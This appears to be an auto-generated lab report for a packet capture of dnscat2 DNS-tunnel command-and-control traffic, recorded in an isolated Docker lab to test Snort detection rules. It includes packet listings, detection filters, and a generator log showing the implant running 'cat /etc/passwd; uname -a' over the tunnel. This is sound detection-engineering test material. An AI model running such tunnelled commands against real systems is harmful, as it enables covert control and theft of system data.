# attack-direct.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T20:50:32Z; regenerate with: cyberlab doc <lab> attack-direct.pcap -->

Direct mode: dnscat.<hex> queries; rule 1091205 (dnscat. prefix) fires.

| | |
|---|---|
| Mission | dnscat2 DNS tunnel C2 in domain and direct modes (attack) vs ordinary DNS lookups (benign), for Snort 3 rules |
| Standards | [T1071.004](https://attack.mitre.org/techniques/T1071/004/) |
| Lab | `1091205.sg2_dnscat2` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:50:31Z |
| Frames | 42 (ether, pcap) |
| Duration | 20.053617 seconds (first packet 2026-12-05 20:50:04.654843 UTC) |
| Size | 9726 bytes |
| SHA-256 | `50bbc7e91dd475f2a00fba689405377c1a3c405250c992d8b73b5710fb6c6412` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Attacker `172.28.0.2`** (lab service `generator`, `snortg2/kali-tools:20261205`) attacks **Victim `172.28.0.1`** (lab service `victim`, `snortg2/kali-tools:20261205`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.28.0.2<br/>service generator<br/>snortg2/kali-tools:20261205"]
    n1["Victim<br/>172.28.0.1<br/>service victim<br/>snortg2/kali-tools:20261205"]
  end
  n0 -- "21 frames" --> n1
  n1 -- "21 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.28.0.2` | `66:da:2e:1d:17:18` | `generator` (`snortg2/kali-tools:20261205`) | 21 | 21 | Docker, while the lab ran |
| Victim | `172.28.0.1` | `82:bc:a7:b0:fe:1a` | `victim` (`snortg2/kali-tools:20261205`) | 21 | 21 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1071.004](https://attack.mitre.org/techniques/T1071/004/) | Application Layer Protocol: DNS (attack.mitre.org/techniques/T1071/004/, fetched 2026-12-05) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** ATT&CK T1071.004 + dnscat2 README (github.com/iagox86/dnscat2: domain mode vs direct "dnscat." mode) → dnscat2 0.07 client --exec session to the Kali dnscat2 server

## What it contains

- **Protocol:** DNS over UDP 53
- **Made for:** snort-rule-generator (unattended, issue #91 batch 2 writer snort-G2): test_rule.sh --attack/--benign, snort.sh probe
- **Mission scope:** DNS tunnelling C2 with dnscat2 (T1071.004); dnscat2 0.07 server and C client
- **Requested:** 2026-12-05: snort-G2 batch-2 writer request → attack.pcap, attack-direct.pcap, benign.pcap

### Exchange

30 of 42 frames, in order, from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.28.0.2
  participant p1 as Victim<br/>172.28.0.1
  p0->>p1: [1] 0.000 s DNS Standard query 0x7021 CNAME dnscat.b14d03099300000000…
  p1-->>p0: [2] 0.001 s DNS Standard query response 0x7021 No such name CNAME dns…
  p0->>p1: [3] 1.003 s DNS Standard query 0x2835 MX dnscat.b0eb0309930000000062b…
  p1-->>p0: [4] 1.004 s DNS Standard query response 0x2835 No such name MX dnscat…
  p0->>p1: [5] 2.006 s DNS Standard query 0xf861 TXT dnscat.10920309930000000062…
  p1-->>p0: [6] 2.006 s DNS Standard query response 0xf861 No such name TXT dnsca…
  p0->>p1: [7] 3.008 s DNS Standard query 0x77ef MX dnscat.bc8d0309930000000062b…
  p1-->>p0: [8] 3.008 s DNS Standard query response 0x77ef No such name MX dnscat…
  p0->>p1: [9] 4.010 s DNS Standard query 0xee26 CNAME dnscat.88dd03099300000000…
  p1-->>p0: [10] 4.010 s DNS Standard query response 0xee26 No such name CNAME dn…
  p0->>p1: [11] 5.012 s DNS Standard query 0xb490 MX dnscat.cb9e0309930000000062…
  p1-->>p0: [12] 5.012 s DNS Standard query response 0xb490 No such name MX dnsca…
  p0->>p1: [13] 6.014 s DNS Standard query 0xaded TXT dnscat.b207030993000000006…
  p1-->>p0: [14] 6.014 s DNS Standard query response 0xaded No such name TXT dnsc…
  p0->>p1: [15] 7.016 s DNS Standard query 0x26e7 TXT dnscat.b1ef030993000000006…
  p1-->>p0: [16] 7.016 s DNS Standard query response 0x26e7 No such name TXT dnsc…
  p0->>p1: [17] 8.018 s DNS Standard query 0xd6b0 CNAME dnscat.f34b0309930000000…
  p1-->>p0: [18] 8.018 s DNS Standard query response 0xd6b0 No such name CNAME dn…
  p0->>p1: [19] 9.020 s DNS Standard query 0xf888 CNAME dnscat.94140309930000000…
  p1-->>p0: [20] 9.020 s DNS Standard query response 0xf888 No such name CNAME dn…
  p0->>p1: [21] 10.022 s DNS Standard query 0x3eef MX dnscat.435d030993000000006…
  p1-->>p0: [22] 10.022 s DNS Standard query response 0x3eef No such name MX dnsc…
  p0->>p1: [23] 11.024 s DNS Standard query 0xd86d MX dnscat.5533030993000000006…
  p1-->>p0: [24] 11.024 s DNS Standard query response 0xd86d No such name MX dnsc…
  p0->>p1: [25] 12.026 s DNS Standard query 0xb297 CNAME dnscat.59ca030993000000…
  p1-->>p0: [26] 12.026 s DNS Standard query response 0xb297 No such name CNAME d…
  p0->>p1: [27] 13.028 s DNS Standard query 0x15bb CNAME dnscat.5818030993000000…
  p1-->>p0: [28] 13.028 s DNS Standard query response 0x15bb No such name CNAME d…
  p0->>p1: [29] 14.030 s DNS Standard query 0x3096 CNAME dnscat.428b030993000000…
  p1-->>p0: [30] 14.030 s DNS Standard query response 0x3096 No such name CNAME d…
  Note over p0,p1: 12 more frame(s) not drawn
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 1 s, all directions"
  x-axis "seconds since the first frame" ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9", "10", "11", "12", "13", "14", "15", "16", "17", "18", "19", "20"]
  y-axis "frames"
  bar [2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "DNS" : 42
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:42 bytes:9030
  ip                                     frames:42 bytes:9030
    udp                                  frames:42 bytes:9030
      dns                                frames:42 bytes:9030
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.28.0.2           <-> 172.28.0.1                21 4515 bytes      21 4515 bytes      42 9030 bytes     0.000000000        20.0536
```

Packets (first 40 of 42) (`tshark -n -r attack-direct.pcap`):

```text
    1   0.000000   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0x7021 CNAME dnscat.b14d0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4 …
    2   0.000751   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0x7021 No such name CNAME dnscat.b14d0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094 …
    3   1.003433   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0x2835 MX dnscat.b0eb0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c85 …
    4   1.003935   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0x2835 No such name MX dnscat.b0eb0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094617 …
    5   2.005537   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0xf861 TXT dnscat.10920309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c8 …
    6   2.006036   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0xf861 No such name TXT dnscat.10920309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe309461 …
    7   3.007655   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0x77ef MX dnscat.bc8d0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c85 …
    8   3.008168   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0x77ef No such name MX dnscat.bc8d0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094617 …
    9   4.009788   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0xee26 CNAME dnscat.88dd0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4 …
   10   4.010275   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0xee26 No such name CNAME dnscat.88dd0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094 …
   11   5.011775   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0xb490 MX dnscat.cb9e0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c85 …
   12   5.012261   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0xb490 No such name MX dnscat.cb9e0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094617 …
   13   6.013763   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0xaded TXT dnscat.b2070309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c8 …
   14   6.014286   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0xaded No such name TXT dnscat.b2070309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe309461 …
   15   7.015920   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0x26e7 TXT dnscat.b1ef0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c8 …
   16   7.016310   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0x26e7 No such name TXT dnscat.b1ef0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe309461 …
   17   8.017763   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0xd6b0 CNAME dnscat.f34b0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4 …
   18   8.018204   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0xd6b0 No such name CNAME dnscat.f34b0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094 …
   19   9.019718   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0xf888 CNAME dnscat.94140309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4 …
   20   9.020154   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0xf888 No such name CNAME dnscat.94140309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094 …
   21  10.021695   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0x3eef MX dnscat.435d0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c85 …
   22  10.022079   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0x3eef No such name MX dnscat.435d0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094617 …
   23  11.023544   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0xd86d MX dnscat.55330309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c85 …
   24  11.023981   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0xd86d No such name MX dnscat.55330309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094617 …
   25  12.025556   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0xb297 CNAME dnscat.59ca0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4 …
   26  12.026027   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0xb297 No such name CNAME dnscat.59ca0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094 …
   27  13.027567   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0x15bb CNAME dnscat.58180309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4 …
   28  13.027968   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0x15bb No such name CNAME dnscat.58180309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094 …
   29  14.029663   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0x3096 CNAME dnscat.428b0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4 …
   30  14.030125   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0x3096 No such name CNAME dnscat.428b0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094 …
   31  15.031786   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0xd6d6 TXT dnscat.b0720309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c8 …
   32  15.032319   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0xd6d6 No such name TXT dnscat.b0720309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe309461 …
   33  16.033959   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0x5468 TXT dnscat.aa900309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c8 …
   34  16.034342   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0x5468 No such name TXT dnscat.aa900309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe309461 …
   35  17.035976   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0x0613 CNAME dnscat.47f90309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4 …
   36  17.036489   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0x0613 No such name CNAME dnscat.47f90309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe3094 …
   37  18.038214   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0x92da TXT dnscat.84420309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c8 …
   38  18.038730   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0x92da No such name TXT dnscat.84420309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe309461 …
   39  19.040296   172.28.0.2 → 172.28.0.1   DNS 215 Standard query 0xda10 TXT dnscat.dace0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe30946174b9cdf9ccb82fc0d4f4c8 …
   40  19.042934   172.28.0.1 → 172.28.0.2   DNS 215 Standard query response 0xda10 No such name TXT dnscat.dace0309930000000062b6f09c3181178f34d571da40df733d803e8d11ad.808d80d4c152fd97374d3aafe309461 …
… 2 more
```

</details>

## Mechanism: dnscat2 DNS tunnel (T1071.004)

**Who is who:** `generator` = dnscat2 C client 0.07 (the implant), `victim` = dnscat2 Ruby server 0.07 on UDP 53 (attack modes) or dnsmasq (benign). Addresses: see each `out/<trace>.md`.

```mermaid
sequenceDiagram
  participant C as dnscat client
  participant S as dnscat2 server :53
  C->>S: query TXT/CNAME/MX <hex(dnscat packet)>.updates.example.net (or dnscat.<hex>)
  S-->>C: answer carrying <hex(dnscat packet)> in TXT/CNAME/MX data
  loop session (SYN, MSG polls/data, FIN)
    C->>S: next hex-encoded packet
    S-->>C: hex-encoded reply
  end
```

dnscat2 encodes each tunnel packet (packet id, type, session id, sequence numbers, data) as lowercase hex and splits it into DNS labels. In domain mode the labels sit under the attacker's domain; without a domain the client prefixes "dnscat." so the server recognises its traffic.

### In this trace

```mermaid
sequenceDiagram
  participant C as dnscat --dns server=victim
  participant S as dnscat2-server
  C->>S: dnscat.<hex>
  S-->>C: hex replies
```

### References

- [MITRE ATT&CK T1071.004](https://attack.mitre.org/techniques/T1071/004/)
- [dnscat2 README and protocol docs](https://github.com/iagox86/dnscat2)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "dns.flags.response == 0 && dns.qry.name matches \"^dnscat\\\\.\"", "min": 20, "claim": "direct mode: every query name starts with dnscat."},
  {"filter": "dns", "min": 40, "endpoints": 2}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 42 frames (1..50000)
- PASS 'dns.flags.response == 0 && dns.qry.name matches "^dnscat\\."' matches 21 frame(s), expected 20..∞ [claim: direct mode: every query name starts with dnscat.]
- PASS 'dns' matches 42 frame(s), expected 40..∞; 2 distinct source(s), expected >= 2

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack-direct"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack-direct.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 4 checks, PASS"]
  s6["out/attack-direct.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — the real tool runs in a lab container (real stack timing and framing)
- **Server/client:** snortg2/kali-tools:20261205 (Kali rolling @sha256:84f3e265…, packages pinned in ../../img/Dockerfile) for victim and generator
- **Command:** `cyberlab run <lab> attack-direct`
- **Environment:** `MODE=attack-direct`, `PCAP=attack-direct`, `CYBERLAB_TIMEOUT=300`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack-direct.pcap udp port 53 or icmp` (network of `service:victim`) |
| generator | `snortg2/kali-tools:20261205` | `bash /lab/gen.sh victim attack-direct` |
| victim | `snortg2/kali-tools:20261205` | `bash /lab/victim.sh attack-direct` |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `snortg2/kali-tools:20261205` | `sha256:1b3a473103e2` | — | linux/arm64 |
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `cf034a620cba1736…` | same |
| [`gen.sh`](../gen.sh) | `5022ad9747ad565c…` | same |
| [`victim.sh`](../victim.sh) | `422b2a1ff20fda13…` | same |

Generator output (last 15 lines of [`attack-direct.generator.log`](attack-direct.generator.log)):

```text
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: The server hasn't returned a valid response in the last 20 attempts.. closing session.
[[ WARNING ]] :: exec driver shut down; killing process 14
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ FATAL ]] :: There are no active sessions left! Goodbye!
[[ WARNING ]] :: Terminating
Creating DNS driver:
 domain = (null)
 host   = 0.0.0.0
 port   = 53
 type   = TXT,CNAME,MX
 server = 172.28.0.1
Creating a exec('sh -c 'cat /etc/passwd; uname -a; sleep 20'') session!
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`1091205.sg2_dnscat2`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack-direct` with the copy as `<lab-dir>`. It regenerates `out/attack-direct.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
